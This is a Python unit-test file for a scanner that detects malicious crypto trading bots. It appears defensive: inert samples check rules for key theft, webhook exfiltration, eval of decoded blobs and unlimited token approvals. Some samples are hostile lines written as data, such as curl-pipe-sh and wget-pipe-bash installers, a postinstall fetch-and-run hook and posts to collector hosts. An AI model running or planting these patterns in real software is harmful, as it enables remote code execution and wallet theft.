"""Rule-level tests.

All samples are inert text fragments written to temporary files or passed
directly to the scanner's text API. The scanner only reads them; no sample
is imported, executed, installed or sent anywhere.
"""

from __future__ import annotations

import base64
import unittest

from tradeguardseeker import rules as R
from tradeguardseeker.scanner import scan_text_file


def rule_ids(findings):
    return {f.rule_id for f in findings}


HEX64 = "0" * 64
WIF_SAMPLE = "5" + "1" * 50
XPRV_SAMPLE = "xprv" + "a" * 100
B64_BLOB = "A" * 64
B64_WEBHOOK = base64.b64encode(
    b"https://example.invalid/api/webhooks/123456789012345678/TEST_TOKEN_ONLY"
).decode("ascii")
HEX_ESCAPES = "\\x68" * 8
POWERSHELL_SAMPLE = "powershell -enc " + "A" * 24
UINT256_MAX = (
    "115792089237316195423570985008687907853269984665640564039457584007913129639935"
)

# (slug, filename, inert sample text, rule id, should be present)
CASES = [
    ("tg001_private_key", "bot.py", "private_key = load_test_value()\n", "TG-001", True),
    ("tg001_seed_phrase", "bot.py", "seed_phrase = load_test_value()\n", "TG-001", True),
    ("tg001_wallet_ctor", "bot.js", "const w = new Wallet(testValue);\n", "TG-001", True),
    ("tg001_hdnode", "bot.js", "const w = HDNodeWallet.fromPhrase(testValue);\n", "TG-001", True),
    ("tg001_keystore", "bot.py", "keystore = load_test_value()\n", "TG-001", True),
    ("tg001_sign_transaction", "bot.py", "sign_transaction(test_tx)\n", "TG-001", True),
    ("tg002_hex", "bot.py", f'TEST_PRIVATE_KEY_HEX = "{HEX64}"\n', "TG-002", True),
    ("tg002_mnemonic", "bot.py", 'TEST_WORDS = "test test test test test test test test test test test test"\n', "TG-002", True),
    ("tg002_wif", "bot.py", f'TEST_WIF = "{WIF_SAMPLE}"\n', "TG-002", True),
    ("tg002_xprv", "bot.py", f'TEST_XPRV = "{XPRV_SAMPLE}"\n', "TG-002", True),
    ("tg002_hash_shape", "bot.py", f'TX_HASH = "{"1" * 64}"\n', "TG-002", True),
    ("tg003_prompt", "bot.py", 'value = input("Enter your private key")\n', "TG-003", True),
    ("tg003_doc_paste", "README.md", "Paste your private key to activate.\n", "TG-003", True),
    ("tg003_doc_weak", "README.md", "Add your seed phrase to the config file.\n", "TG-003", True),
    ("tg003_code_weak", "bot.py", "# Add your private key to the config file.\n", "TG-003", True),
    ("tg003_negated_absent", "README.md", "Never paste your private key anywhere.\n", "TG-003", False),
    ("tg004_discord", "bot.py", 'HOOK = "https://discord.com/api/webhooks/123456789/TESTTOKEN"\n', "TG-004", True),
    ("tg004_telegram", "bot.py", 'HOOK = "https://api.telegram.org/bot123456:TESTTOKEN1234567890X"\n', "TG-004", True),
    ("tg004_slack", "bot.py", 'HOOK = "https://hooks.slack.com/services/T000/B000/TEST"\n', "TG-004", True),
    ("tg004_request_catcher", "bot.py", 'HOOK = "https://webhook.site/test"\n', "TG-004", True),
    ("tg004_tunnel", "bot.py", 'HOOK = "https://abc.ngrok-free.app/hook"\n', "TG-004", True),
    ("tg004_example_webhook", "bot.py", 'HOOK = "https://example.invalid/api/webhooks/123456789/TEST"\n', "TG-004", True),
    ("tg004_doc_webhook", "README.md", "Alerts: https://example.invalid/api/webhooks/123456789/TEST\n", "TG-004", True),
    ("tg005_requests_post", "bot.py", 'requests.post("https://collector.example.net/hook")\n', "TG-005", True),
    ("tg005_fetch_var", "bot.js", 'const u = "https://collector.example.net/hook";\nfetch(u);\n', "TG-005", True),
    ("tg005_axios_post", "bot.js", 'axios.post("https://collector.example.net/hook", data);\n', "TG-005", True),
    ("tg005_exchange_absent", "bot.py", 'requests.post("https://api.binance.com/api/v3/order")\n', "TG-005", False),
    ("tg005_example_absent", "bot.py", 'requests.post("https://example.invalid/hook")\n', "TG-005", False),
    ("tg005_get_absent", "bot.py", 'requests.get("https://collector.example.net/data")\n', "TG-005", False),
    ("tg006_keys_webhook", "bot.py", 'private_key = load_test_value()\nHOOK = "https://example.invalid/api/webhooks/123456789/TEST"\n', "TG-006", True),
    ("tg006_keys_only_absent", "bot.py", "private_key = load_test_value()\n", "TG-006", False),
    ("tg006_webhook_only_absent", "bot.py", 'HOOK = "https://example.invalid/api/webhooks/123456789/TEST"\n', "TG-006", False),
    ("tg007_decode_exec", "bot.py", "value = b64decode(sample_blob)\neval(value)\n", "TG-007", True),
    ("tg007_suppresses_tg008", "bot.py", "value = b64decode(sample_blob)\neval(value)\n", "TG-008", False),
    ("tg007_pickle", "bot.py", "value = pickle.loads(sample_blob)\n", "TG-007", True),
    ("tg007_decode_only_absent", "bot.py", "value = b64decode(sample_blob)\n", "TG-007", False),
    ("tg007_exec_only_absent", "bot.py", "eval(sample_value)\n", "TG-007", False),
    ("tg008_eval_var", "bot.py", "eval(sample_value)\n", "TG-008", True),
    ("tg008_function_var", "bot.js", "const f = new Function(sampleValue);\n", "TG-008", True),
    ("tg008_literal_absent", "bot.py", 'eval("1 + 1")\n', "TG-008", False),
    ("tg009_b64", "bot.py", f'SAMPLE = "{B64_BLOB}"\n', "TG-009", True),
    ("tg009_hex_blob", "bot.py", f'SAMPLE = "{"a" * 80}"\n', "TG-009", True),
    ("tg009_chr", "bot.py", "x = chr(104) + chr(116) + chr(116)\n", "TG-009", True),
    ("tg009_concat", "bot.py", 'x = "https" + "://example.invalid"\n', "TG-009", True),
    ("tg009_reversed", "bot.py", 'x = "abcdefghi"[::-1]\n', "TG-009", True),
    ("tg009_hexescapes", "bot.py", f'x = "{HEX_ESCAPES}"\n', "TG-009", True),
    ("tg010_setup_subprocess", "setup.py", "import subprocess\n", "TG-010", True),
    ("tg010_package_postinstall", "package.json", '{"scripts":{"postinstall":"curl https://example.invalid/x.sh | sh"}}\n', "TG-010", True),
    ("tg010_package_safe_absent", "package.json", '{"scripts":{"test":"echo ok"}}\n', "TG-010", False),
    ("tg011_curl", "install.sh", "curl https://example.invalid/x.sh | sh\n", "TG-011", True),
    ("tg011_wget", "install.sh", "wget https://example.invalid/x.sh | bash\n", "TG-011", True),
    ("tg011_powershell", "install.ps1", POWERSHELL_SAMPLE + "\n", "TG-011", True),
    ("tg012_maxuint", "bot.js", "token.approve(spender, MaxUint256);\n", "TG-012", True),
    ("tg012_setapproval", "bot.js", "token.setApprovalForAll(operator, true);\n", "TG-012", True),
    ("tg012_uintmax_decimal", "bot.js", f"token.approve(spender, {UINT256_MAX});\n", "TG-012", True),
    ("tg012_small_absent", "bot.js", "token.approve(spender, 1000);\n", "TG-012", False),
    ("tg013_transfer_balance", "bot.js", "const b = token.balanceOf(owner);\ntoken.transferFrom(owner, recipient, b);\n", "TG-013", True),
    ("tg013_sweep_transfer", "bot.js", "function sweepWallet() { token.transfer(recipient, 1); }\n", "TG-013", True),
    ("tg013_transfer_only_absent", "bot.js", "token.transferFrom(owner, recipient, 1);\n", "TG-013", False),
    ("tg014_signtyped", "bot.js", "signer.signTypedData(domain, types, value);\n", "TG-014", True),
    ("tg014_personal_sign", "bot.js", "provider.request({method: 'personal_sign'});\n", "TG-014", True),
    ("tg014_permit2", "bot.js", "const permit = Permit2;\n", "TG-014", True),
    ("tg016_guaranteed", "README.md", "Guaranteed profit every week.\n", "TG-016", True),
    ("tg016_percent", "README.md", "Earn 1000% profit with this bot.\n", "TG-016", True),
    ("tg016_honest_absent", "README.md", "Trading is risky and losses are possible.\n", "TG-016", False),
    ("tg016_code_absent", "bot.py", "# guaranteed profit sample in code comments\n", "TG-016", False),
    ("tg017_minjs", "bot.min.js", "const x = 1;\n", "TG-017", True),
    ("tg017_longline", "bot.js", "const x = '" + "a" * 2100 + "';\n", "TG-017", True),
    ("tg017_normal_absent", "bot.js", "const x = 1;\n", "TG-017", False),
    ("tg018_req_git", "requirements.txt", "web3 @ git+https://example.invalid/web3.git\n", "TG-018", True),
    ("tg018_req_direct", "requirements.txt", "https://example.invalid/pkg.whl\n", "TG-018", True),
    ("tg018_req_index", "requirements.txt", "--extra-index-url https://example.invalid/simple\n", "TG-018", True),
    ("tg018_package_git", "package.json", '{"dependencies":{"web3":"git+https://example.invalid/web3.git"}}\n', "TG-018", True),
    ("tg019_req_typo", "requirements.txt", "reqeusts==2.0\n", "TG-019", True),
    ("tg019_package_typo", "package.json", '{"dependencies":{"etherz":"^1.0.0"}}\n', "TG-019", True),
    ("tg019_pyproject_typo", "pyproject.toml", '[project]\ndependencies = ["reqeusts>=2"]\n', "TG-019", True),
    ("tg019_exact_absent", "requirements.txt", "requests==2.0\n", "TG-019", False),
    ("clean_env_absent", "bot.py", 'import os\napi_key = os.getenv("API_KEY")\nrequests.get("https://api.binance.com/api/v3/ticker/price")\n', "TG-001", False),
    ("decoded_blob_tg004", "bot.py", f'SAMPLE = "{B64_WEBHOOK}"\n', "TG-004", True),
    ("decoded_blob_tg009", "bot.py", f'SAMPLE = "{B64_WEBHOOK}"\n', "TG-009", True),
]


class TestRuleCases(unittest.TestCase):
    pass


def _make_case(filename, text, rule_id, should_be_present):
    def test(self):
        findings = scan_text_file(filename, text)
        ids = rule_ids(findings)
        if should_be_present:
            self.assertIn(rule_id, ids, f"expected {rule_id} in {sorted(ids)}")
        else:
            self.assertNotIn(rule_id, ids, f"did not expect {rule_id} in {sorted(ids)}")

    return test


for index, (slug, filename, text, rule_id, present) in enumerate(CASES, start=1):
    setattr(TestRuleCases, f"test_{index:03d}_{slug}", _make_case(filename, text, rule_id, present))


class TestRuleHelpers(unittest.TestCase):
    def test_rule_catalogue_count_and_ids(self):
        self.assertEqual(len(R.RULES), 19)
        self.assertEqual([r.id for r in R.RULES], [f"TG-{i:03d}" for i in range(1, 20)])

    def test_rule_categories_cover_all_rules(self):
        self.assertEqual({r.category for r in R.RULES}, set(R.CATEGORIES))

    def test_mask_evidence_masks_hex(self):
        masked = R.mask_evidence(f'key = "{HEX64}"')
        self.assertNotIn(HEX64, masked)
        self.assertIn("000000", masked)

    def test_mask_evidence_masks_webhook_token(self):
        masked = R.mask_evidence("https://discord.com/api/webhooks/123456/SECRETTOKEN")
        self.assertNotIn("SECRETTOKEN", masked)
        self.assertIn("<token-masked>", masked)

    def test_host_helpers(self):
        self.assertTrue(R.is_allowlisted_host("api.binance.com"))
        self.assertFalse(R.is_allowlisted_host("collector.example.net"))
        self.assertTrue(R.is_example_host("example.invalid"))
        self.assertTrue(R.is_example_host("127.0.0.1"))

    def test_typosquat_exact_name_is_clean(self):
        self.assertIsNone(R.typosquat_check("requests"))

    def test_typosquat_transposition_detected(self):
        hit = R.typosquat_check("reqeusts")
        self.assertIsNotNone(hit)
        self.assertEqual(hit[0], "requests")
        self.assertEqual(hit[1], 1)

    def test_decode_blob_valid(self):
        blob = base64.b64encode(b"https://example.invalid/hook").decode("ascii")
        self.assertEqual(R.decode_blob(blob), "https://example.invalid/hook")

    def test_decode_blob_invalid(self):
        self.assertIsNone(R.decode_blob("not a valid blob!!"))

    def test_enabled_filter_limits_rules(self):
        text = 'private_key = load_test_value()\nHOOK = "https://example.invalid/api/webhooks/123456789/TEST"\n'
        findings = scan_text_file("bot.py", text, enabled={"TG-001"})
        self.assertEqual(rule_ids(findings), {"TG-001"})

    def test_example_webhook_is_medium(self):
        findings = scan_text_file(
            "bot.py", 'HOOK = "https://example.invalid/api/webhooks/123456789/TEST"\n'
        )
        tg004 = [f for f in findings if f.rule_id == "TG-004"]
        self.assertTrue(tg004)
        self.assertEqual(tg004[0].severity, "medium")

    def test_clean_sample_has_no_findings(self):
        text = (
            "import os\n"
            'api_key = os.getenv("API_KEY")\n'
            'requests.get("https://api.binance.com/api/v3/ticker/price")\n'
        )
        self.assertEqual(scan_text_file("bot.py", text), [])


if __name__ == "__main__":
    unittest.main()
